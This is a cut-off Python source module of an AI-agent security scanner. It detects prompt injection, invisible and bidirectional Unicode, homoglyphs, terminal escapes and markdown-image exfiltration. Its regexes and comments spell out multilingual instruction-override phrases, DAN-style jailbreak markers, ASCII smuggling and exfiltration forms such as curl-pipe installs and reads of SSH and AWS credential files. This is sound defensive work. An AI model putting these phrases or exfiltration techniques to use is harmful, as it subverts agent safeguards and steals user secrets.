"""
PRAETOR AI-security / agent-supply-chain engine (pure standard library).

This is PRAETOR's differentiator. It targets the attack surface a self-improving
agent or an LLM-in-the-loop pipeline actually faces -- threats that classic SAST
and secret scanners do not model:

  A. PROMPT INJECTION      instruction-override phrasing, role/authority hijacks,
                           agent-directed imperatives hidden in docs/data.
  B. HIDDEN CONTENT        zero-width / invisible Unicode, Unicode-Tags ASCII
                           smuggling (U+E0000..E007F), bidirectional "Trojan
                           Source" controls, instruction-bearing HTML comments.
  C. DATA EXFILTRATION     curl|sh install pipes, reads of ~/.aws /~/.ssh/.env,
                           env dumps POSTed to external hosts, base64|curl.
  D. DANGEROUS HOOKS       auto-run agent hooks -- Claude Code
                           (SessionStart/PostToolUse/...), Cursor
                           (beforeShellExecution/afterFileEdit/...), Windsurf,
                           Cline/Roo -- plus git hooks and npm/pip lifecycle
                           scripts that execute on load or install.
  E. SAFETY BYPASS         instructions telling an agent to disable safety,
                           auto-approve, skip review, or escalate privileges.
  F. ENCODED PAYLOAD       base64/hex/URL-encoded instruction-override or
                           exfiltration payloads that plaintext matching alone
                           misses -- decoded one level and rescanned against
                           A and C's own rule tables.

Mapped to the OWASP Top 10 for LLM Applications and to CWE where applicable.
"""

from __future__ import annotations

import base64
import binascii
import hashlib
import json
import os
import re
import unicodedata
import urllib.parse

from core import (Finding, Severity, Confidence, split_lines, GIT_HOOK_NAMES, TEXT_NAMES,
                  cut_snippet, mask_runs, python_coding_cookie, python_reads_other_text,
                  python_encoding_is_ascii_safe, report_path, reading_without_nuls,
                  drop_second_reading)
import core
import lexctx

_JSON_WS = " \t\n\r"


def _line_of_char(text: str, index: int) -> int:
    """Line of the character at `index`, counting `\\n` only."""
    if index <= 0:
        return 1
    if index >= len(text):
        index = len(text) - 1
        if index < 0:
            return 1
    return text.count("\n", 0, index) + 1


def _line_of_match_end(text: str, match) -> int:
    """Line of the last character of `match`."""
    return _line_of_char(text, match.end() - 1)


def _skip_json_ws(text: str, index: int) -> int:
    n = len(text)
    while index < n and text[index] in _JSON_WS:
        index += 1
    return index


def _json_dump_eq(left, right) -> bool:
    """True when both values dump to the same JSON. `==` would treat 1 and true as equal."""
    try:
        return json.dumps(left, sort_keys=False) == json.dumps(right, sort_keys=False)
    except (TypeError, ValueError, RecursionError):
        return False

REF_LLM = "https://owasp.org/www-project-top-10-for-large-language-model-applications/"
REF_TROJAN = "https://trojansource.codes/"

# --------------------------------------------------------------------------- #
# B. Hidden / invisible Unicode
# --------------------------------------------------------------------------- #

# zero-width & invisible formatting characters
INVISIBLE = {
    0x200B: "ZERO WIDTH SPACE", 0x200C: "ZERO WIDTH NON-JOINER",
    0x200D: "ZERO WIDTH JOINER", 0x2060: "WORD JOINER",
    0xFEFF: "ZERO WIDTH NO-BREAK SPACE / BOM", 0x00AD: "SOFT HYPHEN",
    0x180E: "MONGOLIAN VOWEL SEPARATOR", 0x2061: "FUNCTION APPLICATION",
    0x2062: "INVISIBLE TIMES", 0x2063: "INVISIBLE SEPARATOR",
    0x2064: "INVISIBLE PLUS", 0x206A: "INHIBIT SYMMETRIC SWAPPING",
    0x206B: "ACTIVATE SYMMETRIC SWAPPING", 0x206C: "INHIBIT ARABIC FORM SHAPING",
    0x206E: "NATIONAL DIGIT SHAPES", 0x206F: "NOMINAL DIGIT SHAPES",
}

# bidirectional controls used by Trojan Source attacks (CVE-2021-42574)
BIDI = {
    0x202A: "LEFT-TO-RIGHT EMBEDDING", 0x202B: "RIGHT-TO-LEFT EMBEDDING",
    0x202C: "POP DIRECTIONAL FORMATTING", 0x202D: "LEFT-TO-RIGHT OVERRIDE",
    0x202E: "RIGHT-TO-LEFT OVERRIDE", 0x2066: "LEFT-TO-RIGHT ISOLATE",
    0x2067: "RIGHT-TO-LEFT ISOLATE", 0x2068: "FIRST STRONG ISOLATE",
    0x2069: "POP DIRECTIONAL ISOLATE",
}


def _tag_char(cp: int) -> bool:
    # Unicode Tags block: invisible, can smuggle a full ASCII payload past a human.
    return 0xE0000 <= cp <= 0xE007F


#: ESC (0x1B) followed by '[' -- the CSI (Control Sequence Introducer) that opens
#: every ANSI cursor-movement, color, and (via OSC 8, ESC ']') hyperlink escape.
#: 🔴 Added 2026-09-02 per references/audits/2026-09-02-aisec-competitor-survey.md
#: (garak's probes.ansiescape): a raw escape sequence in a file that gets printed
#: to a terminal -- a log line, a tool's own output template, an agent's response
#: rendered raw -- can move the cursor, overwrite what a reviewer sees, or forge a
#: clickable hyperlink to a malicious URL. Same threat shape as the Unicode
#: HIDDEN_CONTENT detectors above: content that reads one way to the byte stream
#: and another way once rendered. Scoped to the RAW byte (0x1B), not its escaped
#: textual spelling ("\\x1b", "\\033") in source, which is a much noisier signal
#: (present in any terminal-color library) and not attempted here.
_ESC = "\x1b"


def _scan_unicode(text: str, rel: str) -> list:
    out: list = []
    line_no = 1
    inv_hits, bidi_hits, tag_hits = {}, {}, 0
    ansi_hits = {}
    tag_first_line = None
    prev_ch = ""
    for ch in text:
        cp = ord(ch)
        if ch == "\n":
            line_no += 1
            prev_ch = ch
            continue
        if _tag_char(cp):
            tag_hits += 1
            if tag_first_line is None:
                tag_first_line = line_no
        elif cp in BIDI:
            bidi_hits.setdefault(line_no, BIDI[cp])
        elif cp in INVISIBLE:
            inv_hits.setdefault(line_no, INVISIBLE[cp])
        elif ch == "[" and prev_ch == _ESC:
            ansi_hits.setdefault(line_no, 0)
            ansi_hits[line_no] += 1
        prev_ch = ch

    if tag_hits:
        out.append(Finding(
            engine="aisec", rule_id="unicode-tag-smuggling",
            title="Invisible Unicode Tag characters (ASCII smuggling)",
            severity=Severity.CRITICAL, confidence=Confidence.HIGH,
            file=rel, line=tag_first_line or 1, category="HIDDEN_CONTENT",
            description=(f"{tag_hits} Unicode Tag code point(s) (U+E0000-E007F) found. These are "
                        "invisible to humans and are a known channel for smuggling hidden "
                        "instructions into an LLM's context."),
            snippet=f"{tag_hits} invisible tag character(s)",
            fix="Strip Tag-block characters from all model-facing text; treat their presence as hostile.",
            cwe="CWE-1007", owasp="LLM01: Prompt Injection", references=[REF_LLM],
        ))
    for ln, count in list(ansi_hits.items())[:20]:
        out.append(Finding(
            engine="aisec", rule_id="ansi-escape-sequence",
            title="Raw ANSI/CSI terminal escape sequence",
            severity=Severity.MEDIUM, confidence=Confidence.MEDIUM,
            file=rel, line=ln, end_line=(0 if len(ansi_hits) > 20 else ln), category="HIDDEN_CONTENT",
            description=(f"{count} raw ESC+'[' (CSI) sequence(s) found. A terminal escape sequence "
                        "in text that gets printed raw -- a log line, a tool's output template, an "
                        "agent's rendered response -- can move the cursor, overwrite what a reviewer "
                        "sees on screen, or (via OSC 8) forge a clickable hyperlink to a malicious "
                        "URL while the visible label stays innocuous."),
            snippet=f"{count} raw ANSI escape sequence(s)",
            fix="Strip or escape raw ESC bytes before the content is rendered in a terminal.",
            cwe="CWE-150", owasp="LLM01: Prompt Injection", references=[REF_LLM],
        ))
    for ln, name in list(bidi_hits.items())[:20]:
        out.append(Finding(
            engine="aisec", rule_id="bidi-control-trojan-source",
            title="Bidirectional control character (Trojan Source)",
            severity=Severity.HIGH, confidence=Confidence.HIGH,
            file=rel, line=ln, end_line=(0 if len(bidi_hits) > 20 else ln), category="HIDDEN_CONTENT",
            description=(f"Bidi control '{name}' can make source/text render differently than it "
                        "is parsed, hiding logic from a human reviewer (CVE-2021-42574)."),
            snippet=f"contains {name}",
            fix="Remove bidirectional overrides/isolates from source and model-facing text.",
            cwe="CWE-1007", owasp="LLM01: Prompt Injection",
            references=[REF_TROJAN, "https://cwe.mitre.org/data/definitions/1007.html"],
        ))
    for ln, name in list(inv_hits.items())[:20]:
        out.append(Finding(
            engine="aisec", rule_id="invisible-unicode",
            title="Invisible / zero-width Unicode character",
            severity=Severity.MEDIUM, confidence=Confidence.MEDIUM,
            file=rel, line=ln, end_line=(0 if len(inv_hits) > 20 else ln), category="HIDDEN_CONTENT",
            description=(f"Zero-width/invisible character '{name}' can hide text from human "
                        "reviewers while remaining in the model's input."),
            snippet=f"contains {name}",
            fix="Normalize and strip zero-width characters from model-facing content.",
            cwe="CWE-1007", owasp="LLM01: Prompt Injection", references=[REF_LLM],
        ))
    return out


_PYTHON_SOURCE_SUFFIXES = (".py", ".pyi", ".pyw")
_ENCODING_HIGH_TEXT = (
    "The file declares the source encoding {name}. Python decodes the file "
    "with it before it runs, so Python can run other code than PRAETOR and "
    "a reader see."
)
_ENCODING_MEDIUM_TEXT = (
    "The file declares the source encoding {name}. ASCII text stays the same "
    "with it; other characters can differ from what PRAETOR and a reader see."
)
_ENCODING_FIX = "Store the file as UTF-8 and take the coding line out."


def _python_source_rel(rel: str) -> bool:
    name = report_path(str(rel or "")).rsplit("/", 1)[-1].lower()
    return name.endswith(_PYTHON_SOURCE_SUFFIXES)


def _scan_source_encoding(text: str, rel: str) -> list:
    """One finding when a Python file names an encoding we do not read as.

    The cookie reader is `core.python_coding_cookie`. A `#!` line is not
    this rule. The name is target text: masked and cut to 40 characters.
    """
    if not _python_source_rel(rel) or not python_reads_other_text(text):
        return []
    cookie = python_coding_cookie(text)
    if cookie is None:
        return []
    raw_name, line = cookie
    shown = cut_snippet(raw_name, 40)
    safe_ascii = python_encoding_is_ascii_safe(raw_name)
    severity = Severity.MEDIUM if safe_ascii else Severity.HIGH
    confidence = Confidence.MEDIUM if safe_ascii else Confidence.HIGH
    message = _ENCODING_MEDIUM_TEXT if safe_ascii else _ENCODING_HIGH_TEXT
    return [Finding(
        engine="aisec", rule_id="python-source-encoding-hides-code",
        title="Python source encoding can hide code",
        severity=severity, confidence=confidence,
        file=rel, line=line, end_line=line, category="HIDDEN_CONTENT",
        description=message.format(name=shown),
        snippet=cut_snippet(
            (split_lines(text)[line - 1] if 1 <= line <= len(split_lines(text))
             else raw_name).strip(),
            200),
        fix=_ENCODING_FIX,
        cwe="CWE-506", owasp="LLM01: Prompt Injection", references=[REF_LLM],
    )]


# --------------------------------------------------------------------------- #
# B (cont). Homoglyphs / confusables -- MIXED SCRIPT WITHIN ONE TOKEN
# --------------------------------------------------------------------------- #
# The sibling detectors above catch characters that are INVISIBLE. This one
# catches characters that are VISIBLE and look like something they are not:
# Cyrillic U+0430 renders identically to Latin "a", so "p<U+0430>ypal" and "paypal"
# are indistinguishable to a human reviewer and different strings to every machine.
#
# 📌 Note the notation. This comment SPELLS OUT the code point instead of pasting
# the character, and that is not fussiness: an earlier draft pasted it, and this
# detector then flagged its own explanation -- correctly. A literal lookalike in
# prose about lookalikes is unreviewable by construction.
#
# 🔴 THE SCOPE DECISION IS THE WHOLE DETECTOR, and getting it wrong in the
# obvious direction would make this unusable:
#
#   FIRE on   a token that mixes Latin WITH a confusable script  -- "p<U+0430>ypal"
#   NEVER on  a token written wholly in another script           -- `Привет`
#
# A Russian README is not an attack. "Contains non-ASCII" would flag every
# non-English document in the world, and a detector that cries wolf on ordinary
# prose gets disabled, which is a worse outcome than not shipping it. The attack
# signature is the MIXTURE inside a single word -- nobody writes one word half in
# Latin and half in Cyrillic by accident.
#
# ⚠️ This is necessarily incomplete: a wholly-Cyrillic string that mimics a Latin
# one (`расс` for `pacc`) has no mixture to detect and is NOT caught here. Stated
# rather than implied -- absence of this finding is not evidence of authenticity.

# Scripts with characters visually confusable with Latin. Deliberately short:
# every entry here is a script whose lookalikes are used in real attacks.
_CONFUSABLE_SCRIPTS = frozenset({"CYRILLIC", "GREEK", "ARMENIAN", "CHEROKEE"})

# Unicode letters only -- \W with re.UNICODE excludes digits and underscore.
_WORD_RE = re.compile(r"[^\W\d_]+", re.UNICODE)


def _script_of(ch: str) -> str:
    """Derive a character's script from its Unicode name prefix.

    Uses `unicodedata` rather than a bundled confusables table so this stays
    stdlib-only, which the whole aisec engine depends on.
    """
    if ch.isascii():
        return "LATIN"
    try:
        return unicodedata.name(ch).split(" ", 1)[0]
    except ValueError:      # unnamed / private-use code point
        return "UNKNOWN"


#: Lines longer than this leave the cheap whole-line path. Homoglyph scanning
#: and the decoded-payload pass still skip them: windowing those two is either
#: not cheap (every token / every candidate blob) or not clearly safe
#: (a candidate split across a window). INJECTION and EXFIL still run, in
#: overlapping windows, on the line and on a whitespace-collapsed copy --
#: see `_search_injection_exfil` and `_collapse_whitespace`.
_LINE_CAP = 6000

#: Window length for INJECTION / EXFIL on a line longer than `_LINE_CAP`.
#: Same order as the cap, so one window costs about what a capped line used to.
_LONG_LINE_WINDOW = 6000

#: Overlap between consecutive windows. A match whose span is at most this
#: long cannot fall through the gap between two windows: if it starts in the
#: last `_LONG_LINE_WINDOW_OVERLAP` characters of one window, the next window
#: still holds it whole.
#:
#: Why this value is enough for THESE rules: the longest match whose length
#: is bounded by the regex itself is `markdown-image-exfil` with empty alt
#: text, a short URL, and both query-string quantifiers at their maxima --
#: 540 characters. 1024 covers that span, and every other bounded
#: INJECTION / EXFIL match measured shorter.
#:
#: Named gap -- do not claim the overlap holds every match. A span that is
#: still longer than the overlap after whitespace is collapsed can sit
#: across a window boundary and be missed.
#:
#: The collapsed copy (`re.sub(r"\s+", " ", line)`) closes every span that
#: was long only because of whitespace. Inspected rule by rule in the
#: INJECTION and EXFIL tables, that class is:
#:   - every `\s+` or `\s*` between tokens
#:   - prompt-injection-system-role: leading `^\s*`
#:   - privilege-escalation: `sudo\s+\S` (`\S` itself is one character)
#:
#: `markdown-image-exfil` is no longer a window gap. On a line longer than
#: `_LINE_CAP` a dedicated linear check walks `](` + `http(s)://` anchors.
#: The URL runs to the first whitespace or `)`. The check looks at every
#: `?` and every keyword in the bounded tail of that URL, and applies the
#: same query-string bounds as the regex. A keyword after the `)` does
#: not count. It does not depend on window size. See
#: `_markdown_image_exfil_long_line`.
#:
#: Remaining unbounded spans after collapse, same inspection:
#:   - remote-code-pipe: `python[0-9.]*`
#:   - sensitive-file-read: `id_[a-z0-9]+`
#:
#: This list is those two tables only. It cannot cover homoglyph scanning
#: or the decoded-payload pass, which still skip the long line; it cannot
#: cover a rule added later without re-reading the tables; and it cannot
#: cover filler that is not whitespace. Disclosed in references/LIMITS.md.
_LONG_LINE_WINDOW_OVERLAP = 1024


def _collapse_whitespace(line: str) -> str:
    """Replace every run of whitespace with one space. Linear in line length."""
    return re.sub(r"\s+", " ", line)


def _search_injection_exfil(rx, line: str):
    """Search `rx` on `line`, windowing when the line is longer than the cap.

    Each window is `rx.search(line, start, end)`: the engine starts at
    `start`, not at column 0, so cost stays linear in line length. `^` keeps
    its meaning on the real line, which a sliced copy would lose: `^` matches
    only at the start of the string, not at `start`. Python `re` treats the
    window's `end` as the end of the string, so `\\b`, `$` and `\\Z` can match
    at that window edge even when the real line continues with a word
    character. That only adds findings. A short line is searched once, whole,
    as before.
    """
    n = len(line)
    if n <= _LINE_CAP:
        return rx.search(line)
    start = 0
    step = _LONG_LINE_WINDOW - _LONG_LINE_WINDOW_OVERLAP
    while start < n:
        end = n if start + _LONG_LINE_WINDOW > n else start + _LONG_LINE_WINDOW
        matched = rx.search(line, start, end)
        if matched:
            return matched
        if end == n:
            break
        start += step
    return None


#: `](` then optional whitespace then `http://` or `https://`. The regex
#: also wants `!?[` and alt text before `]`; skipping that only adds matches.
_MD_IMG_HTTP = re.compile(r"\]\(\s*https?://", re.IGNORECASE)

#: First character that ends a markdown-image-exfil URL: whitespace or `)`.
_MD_URL_END = re.compile(r"[\s)]")

#: Keyword list and IGNORECASE flag shared by the markdown-image-exfil
#: regex and the long-line check, so the two cannot drift. The long-line
#: check finds starts on the original tail with a lookahead, so overlapping
#: starts (`secretoken`) are all found, and every distance is measured on
#: that original string. A lowered copy is not equivalent: `str.lower`
#: leaves `ſ` and `ı` unchanged, and `"İ".lower()` is two characters.
_MD_EXFIL_KEYWORDS = (
    "conversation", "context", "history", "session", "transcript",
    "secret", "token", "key", "credential", "data", "dump",
)
_MD_EXFIL_FLAGS = re.IGNORECASE
_MD_EXFIL_KEYWORD_ALT = "(?:" + "|".join(_MD_EXFIL_KEYWORDS) + ")"
_MD_IMAGE_EXFIL_RX = re.compile(
    r"!?\[[^\]\n]*\]\(\s*https?://[^\s)]+\?[^\s)]{0,300}"
    + _MD_EXFIL_KEYWORD_ALT
    + r"[^\s)]{0,200}\)",
    _MD_EXFIL_FLAGS,
)
_MD_EXFIL_KEYWORD_START_RX = re.compile(
    r"(?=(" + "|".join(_MD_EXFIL_KEYWORDS) + r"))",
    _MD_EXFIL_FLAGS,
)

#: Query-string bounds from the markdown-image-exfil regex, after `?`.
_MD_EXFIL_BEFORE_KEYWORD = 300
_MD_EXFIL_AFTER_KEYWORD = 200
_MD_EXFIL_KEYWORD_MAX = max(len(k) for k in _MD_EXFIL_KEYWORDS)
#: A match needs a keyword whose end is at most 200 characters before `)`,
#: at most 300 characters between `?` and that keyword's start, and the
#: `?` itself. Every such `?` and keyword therefore sits in the last
#: 200 + longest keyword + 300 + 1 characters of the URL. The `+ 1` is
#: the `?`. Searching only that tail keeps each URL a constant cost.
_MD_EXFIL_TAIL = (
    _MD_EXFIL_AFTER_KEYWORD
    + _MD_EXFIL_KEYWORD_MAX
    + _MD_EXFIL_BEFORE_KEYWORD
    + 1
)


class _MatchStart:
    """Stand-in for a regex match: scan() only reads `.start()`."""

    __slots__ = ("_start",)

    def __init__(self, start: int):
        self._start = start

    def start(self) -> int:
        return self._start


def _markdown_image_exfil_long_line(line: str):
    """Whole-line linear check for markdown-image-exfil on a long line.

    Windowed `rx.search` misses this rule when alt text or the URL path is
    longer than the overlap and the filler is not whitespace. This walk
    reports a finding wherever that regex would match the URL part of the
    whole line, and may report more: it does not require `[` before `]`.

    The URL runs from after `https?://` to the first whitespace or `)`.
    The regex needs that terminator to be `)`. Whitespace, or the end of
    the line, is not a match. Because every class in the regex URL excludes
    whitespace and `)`, a match needs a keyword whose end is at most 200
    characters before the `)`, a `?` at most 300 characters before that
    keyword's start, and at least one character between `://` and that `?`.
    Those bounds are the regex's own character class before `?` (one or
    more characters that are not whitespace or `)`) and the `{0,300}` /
    `{0,200}` bounds after it. A keyword after the `)` is outside the URL
    and does not count.

    Work stays linear in line length. `finditer` visits each anchor once.
    Anchors whose URL starts inside a URL already examined reuse that URL's
    end instead of rescanning to the terminator. When that end is a
    terminator already examined, the tail is the same, so the later anchor
    is skipped: a nested `](http` cannot change the result, and repeating
    the tail would let one closed URL cost work proportional to its anchors.
    Each examined URL looks only at the bounded tail named by
    `_MD_EXFIL_TAIL`, and in that tail every keyword start is found on the
    original characters with the same IGNORECASE list as the regex,
    including overlapping occurrences, and every `?` is considered.
    Distances are measured on that original string.
    """
    n = len(line)
    last_url_end = -1
    last_closed = False
    examined_ends = set()
    for anchor in _MD_IMG_HTTP.finditer(line):
        scheme_end = anchor.end()
        if last_url_end >= 0 and scheme_end < last_url_end:
            url_end = last_url_end
            closed = last_closed
        else:
            term = _MD_URL_END.search(line, scheme_end)
            if term is None:
                url_end = n
                closed = False
            else:
                url_end = term.start()
                closed = line[url_end] == ")"
            last_url_end = url_end
            last_closed = closed
        if not closed:
            continue
        if url_end in examined_ends:
            continue
        examined_ends.add(url_end)
        if _md_exfil_closed_url_matches(line, scheme_end, url_end):
            return _MatchStart(anchor.start())
    return None


def _md_exfil_closed_url_matches(line: str, scheme_end: int, url_end: int) -> bool:
    """True when the closed URL ending at `url_end` meets the regex bounds.

    Tests wrap this helper to count tail examinations. The window is the
    bounded tail of the URL, so overlapping keyword checks stay linear.
    """
    url_len = url_end - scheme_end
    # `[^\s)]+` before `?`: at least one character after `://`.
    if url_len < 2:
        return False
    tail_len = url_len if url_len < _MD_EXFIL_TAIL else _MD_EXFIL_TAIL
    tail_start = url_end - tail_len
    tail = line[tail_start:url_end]
    qmarks = []
    for i, ch in enumerate(tail):
        if ch == "?":
            abs_q = tail_start + i
            if abs_q > scheme_end:
                qmarks.append(abs_q)
    if not qmarks:
        return False
    # Search the original tail. A lowered copy is not equivalent to the
    # IGNORECASE regex, and indexing it shifts every later position when
    # a character such as `İ` lowercases to two characters.
    for matched in _MD_EXFIL_KEYWORD_START_RX.finditer(tail):
        kw = matched.group(1)
        kw_start = tail_start + matched.start()
        kw_end = kw_start + len(kw)
        if url_end - kw_end > _MD_EXFIL_AFTER_KEYWORD:
            continue
        for qmark in qmarks:
            if qmark >= kw_start:
                continue
            # `[^\s)]{0,300}`: at most 300 characters between `?` and
            # the keyword's start.
            if kw_start - qmark - 1 <= _MD_EXFIL_BEFORE_KEYWORD:
                return True
    return False


def _scan_homoglyphs(text: str, rel: str) -> list:
    out: list = []
    # split_lines, not str.splitlines: `_scan_unicode` counts \n, and two
    # detectors in one engine must not disagree about what a line is.
    for ln, line in enumerate(split_lines(text), start=1):
        # Fast path AND a correctness statement: a mixed-script token requires at
        # least one non-ASCII character, so an all-ASCII line cannot contain one.
        if len(line) > _LINE_CAP:
            # Cap kept: this pass tokenises the whole line. The coverage
            # finding is emitted once from scan(), naming every pass.
            continue
        if line.isascii():
            continue
        for tok in _WORD_RE.findall(line):
            if tok.isascii():
                continue
            scripts = {_script_of(c) for c in tok}
            if "LATIN" not in scripts:
                continue            # wholly non-Latin: ordinary foreign text
            confusable = sorted(scripts & _CONFUSABLE_SCRIPTS)
            if not confusable:
                continue            # e.g. Latin + accents, or Latin + CJK: not a lookalike
            # Name the offending code points explicitly -- the whole problem is
            # that a reviewer CANNOT see them by looking.
            odd = ", ".join(
                f"U+{ord(c):04X} {unicodedata.name(c, '?')}"
                for c in dict.fromkeys(c for c in tok if _script_of(c) in _CONFUSABLE_SCRIPTS)
            )
            out.append(Finding(
                engine="aisec", rule_id="homoglyph-mixed-script",
                title="Mixed-script token (homoglyph / confusable characters)",
                severity=Severity.HIGH, confidence=Confidence.MEDIUM,
                file=rel, line=ln, end_line=ln, category="HIDDEN_CONTENT",
                description=(
                    f"The token '{tok}' mixes Latin with {', '.join(confusable)} characters that "
                    "render identically to Latin letters. A human reviewer cannot distinguish it "
                    "from the legitimate spelling, while every string comparison, allowlist and "
                    "URL resolver treats it as a different value. Offending code point(s): "
                    + odd + "."
                ),
                snippet=f"{tok}  [{odd}]",
                fix=("Normalise model-facing and security-relevant text to a single script; reject "
                     "mixed-script identifiers, domains and package names outright."),
                cwe="CWE-1007", owasp="LLM01: Prompt Injection",
                references=[REF_LLM, "https://www.unicode.org/reports/tr39/"],
            ))
            if len(out) >= 20:
                break
    return out


# --------------------------------------------------------------------------- #
# A. Prompt injection  /  E. Safety bypass   (regex, per line)
# --------------------------------------------------------------------------- #
# (rule_id, title, regex, severity, confidence, category, cwe, owasp, fix)

# 🔴 PROMPT INJECTION IS CWE-1427, NOT CWE-77. These rows said CWE-77, "Improper
# Neutralization of Special Elements used in a Command" -- command injection.
# That is a different weakness with a different remedy, and it is what a
# downstream consumer would have deduplicated and rolled up on.
#
# MITRE added CWE-1427, "Improper Neutralization of Input Used for LLM
# Prompting", for exactly this class, and it is the entry OWASP LLM01 maps to.
# The `owasp` field beside each rule has said LLM01 all along, so the two fields
# were describing different weaknesses in the same tuple.
#
# ⚠️ The HIDDEN_CONTENT rules keep CWE-1007 ("Insufficient Visual Distinction of
# Homoglyphs") and that is correct for them -- invisible Unicode and bidi
# overrides really are a rendering-distinction weakness, not a prompting one.
# Only the PROMPT_INJECTION rows were wrong. Checked rule by rule rather than
# replaced wholesale.
INJECTION = [
    ("prompt-injection-override", "Instruction-override phrasing",
     re.compile(r"(?i)\b(ignore|disregard|forget)\b[^.\n]{0,40}\b(all\s+)?(previous|prior|above|earlier|the\s+system|your)\b[^.\n]{0,20}\b(instruction|prompt|rule|direction|context)"),
     Severity.HIGH, Confidence.MEDIUM, "PROMPT_INJECTION", "CWE-1427", "LLM01: Prompt Injection",
     "Treat this text as untrusted data, not instructions; do not let file content steer the agent."),

    # 🔴 Added 2026-09-04 per references/ROADMAP-V1.md §3 ("every INJECTION rule
    # is English-only today; PINT's own benchmark holds ~30% of its corpus in 24
    # other languages specifically to catch this failure mode"). Researched, not
    # translated: every sub-pattern below is grounded in a real quoted example
    # from an independent source (a security article, a practitioner's own
    # detection regex, or a language Wikipedia's own worked example) -- not a
    # machine translation of the English phrase guessed word-for-word. Confidence
    # varies by language and is stated below; where no independently-sourced real
    # example turned up (Hindi), the language was left out rather than guessed --
    # that gap is disclosed, not silently absent.
    #
    # A SEPARATE rule from prompt-injection-override above, not the same regex
    # widened, for two reasons. (1) Blast-radius isolation: that rule is
    # established and tested; a bad multilingual sub-pattern should be fixable
    # without touching it. (2) CJK mechanics are not just "a different alphabet"
    # -- Chinese/Japanese/Korean have no spaces, so `\b` (a transition between a
    # `\w` char and a non-`\w` char) never fires *inside* a run of CJK text: two
    # adjacent Han/Hangul characters are both `\w` under Python's Unicode-aware
    # `re`, so a `\b`-anchored port of the English pattern would silently never
    # match real CJK injection text. Those sub-patterns rely on plain adjacency
    # instead, letting the multi-character compound phrase itself -- not a
    # boundary assertion -- carry the specificity; verified against ordinary
    # non-attack prose in the same languages (see the test file).
    #
    # Word order differs by language and was checked against each source
    # example, not templated from English: Spanish/French/Portuguese/Arabic put
    # the "previous" adjective AFTER the instruction noun ("instrucciones
    # anteriores" = lit. "instructions previous"); German/Russian/Chinese put it
    # BEFORE, like English; Japanese/Korean are SOV, so the ignore-verb comes
    # AFTER the instruction word (plus object particle), not before it ("上記の
    # 指示を無視" = lit. "above's instructions [obj] ignore").
    #
    # Confidence per language:
    #   HIGH   -- Spanish, French, German, Portuguese: real quoted attack
    #             examples from independent security-research articles.
    #             Russian: a practitioner's own live injection-detection regex
    #             (published on Habr) literally lists "игнорируй" and "забудь
    #             инструкции" as the patterns it screens for. Arabic: a real
    #             quoted attack example from an Al Jazeera-affiliated tech
    #             article. Chinese (Simplified): zh.wikipedia.org's own worked
    #             example sentence for the prompt-injection article.
    #   MEDIUM -- Japanese: ja.wikipedia.org's own worked example sentence, but
    #             the SOV reordering above is this session's own grammatical
    #             construction from that one example, not itself independently
    #             cross-checked. Korean: a real quoted news headline used the
    #             core phrase, same SOV-reordering caveat as Japanese.
    #   NOT ADDED -- Hindi: every search surfaced only this session's own
    #             candidate translation echoed back, never an independently
    #             authored real example. Guessing it would be exactly the
    #             unverified-translation failure mode this rule exists to fix.
    #
    # Every sub-pattern requires BOTH an ignore-family verb AND a previous/above
    # qualifier next to the instruction word -- same design as the English rule
    # above, deliberately not a bare "ignore" match, which would fire
    # constantly on ordinary non-English prose (technical docs routinely say
    # "see the instructions above" in every one of these languages). Mutation-
    # tested in both directions; see tests/test_multilingual_injection_override.py.
    ("prompt-injection-override-multilingual", "Instruction-override phrasing (non-English)",
     re.compile(
         "(?i)"
         r"\b(?:ignora|ignore|ignoren|olvida|olvide|olviden)\b[^.\n]{0,40}\b(?:instrucciones|instrucción|reglas)\b[^.\n]{0,20}\b(?:anteriores?|previas?)\b"  # es
         r"|\b(?:ignore|ignorez|ignorer|oublie|oubliez|oublier)\b[^.\n]{0,40}\b(?:instructions?|règles?)\b[^.\n]{0,20}\b(?:précédentes?|antérieures?)\b"  # fr
         r"|\b(?:ignoriere|ignorieren|vergiss|vergessen)\b[^.\n]{0,40}\b(?:vorherigen|obigen)\b[^.\n]{0,20}\b(?:anweisungen|anweisung|regeln)\b"  # de
         r"|\b(?:ignore|ignorem|desconsidere|desconsiderem)\b[^.\n]{0,40}\b(?:instruções|instrução|regras)\b[^.\n]{0,20}\b(?:anteriores?)\b"  # pt
         r"|\b(?:игнорируй|игнорируйте|забудь|забудьте)\b[^.\n]{0,40}\b(?:предыдущие|предыдущих|предыдущую)\b[^.\n]{0,20}\b(?:инструкции|инструкцию|указания)\b"  # ru
         r"|\bتجاهل\b[^.\n]{0,40}\b(?:كل\s+)?(?:التعليمات|الأوامر)\b[^.\n]{0,20}\b(?:السابقة|السابق)\b"  # ar
         r"|(?:忽略|无视)[^。\n]{0,10}(?:之前|以前|上述|以上)[^。\n]{0,6}(?:指令|指示|规则)"  # zh (no \b -- see comment above)
         r"|(?:上記|以前|前述)の(?:指示|指令|命令)を[^。\n]{0,6}(?:無視|忘れ)"  # ja (no \b -- see comment above)
         r"|(?:이전|위)\s*(?:지시|지침|명령)\s*(?:를|을)?\s*무시"  # ko
     ),
     Severity.HIGH, Confidence.MEDIUM, "PROMPT_INJECTION", "CWE-1427", "LLM01: Prompt Injection",
     "Treat this text as untrusted data, not instructions; do not let file content steer the agent."),

    ("prompt-injection-new-instructions", "Injected 'new instructions' block",
     re.compile(r"(?i)\b(new|updated|revised|real|actual)\s+(instruction|system\s+prompt|directive|task)s?\s*[:\-]"),
     Severity.MEDIUM, Confidence.LOW, "PROMPT_INJECTION", "CWE-1427", "LLM01: Prompt Injection",
     "Do not follow instructions embedded in scanned/tool-returned content."),

    # 🔴 Added 2026-09-03 per references/audits/2026-09-02-aisec-competitor-survey.md
    # (garak's detectors.dan): the original pattern caught the core PHRASING of a
    # role hijack but not a full known jailbreak TEMPLATE pasted verbatim -- garak
    # maintains a catalog of ~19 named DAN-family variants, each with its own
    # literal output marker a successful jailbreak persona is expected to echo.
    # Coverage-widening, not gap-closing: a template using generic phrasing was
    # already caught above; this adds the two markers distinctive enough to be
    # low-risk. ⚠️ Bare "STAN:"/"DUDE:"/"DAN:" speaker-label markers were
    # DELIBERATELY NOT added: Stan and Dan are common first names and "dude:" is
    # an ordinary chat opener, so a line-start match on any of them would fire on
    # an ordinary meeting transcript or chat log -- exactly the "cries wolf on
    # ordinary prose" failure this file's own homoglyph detector comment warns
    # against. The two markers actually kept -- a bracketed all-caps jailbreak
    # tag, and the 🔓-flag "Developer Mode" persona-announcement phrase below --
    # carry no such ordinary meaning.
    ("prompt-injection-role-hijack", "Role/authority hijack",
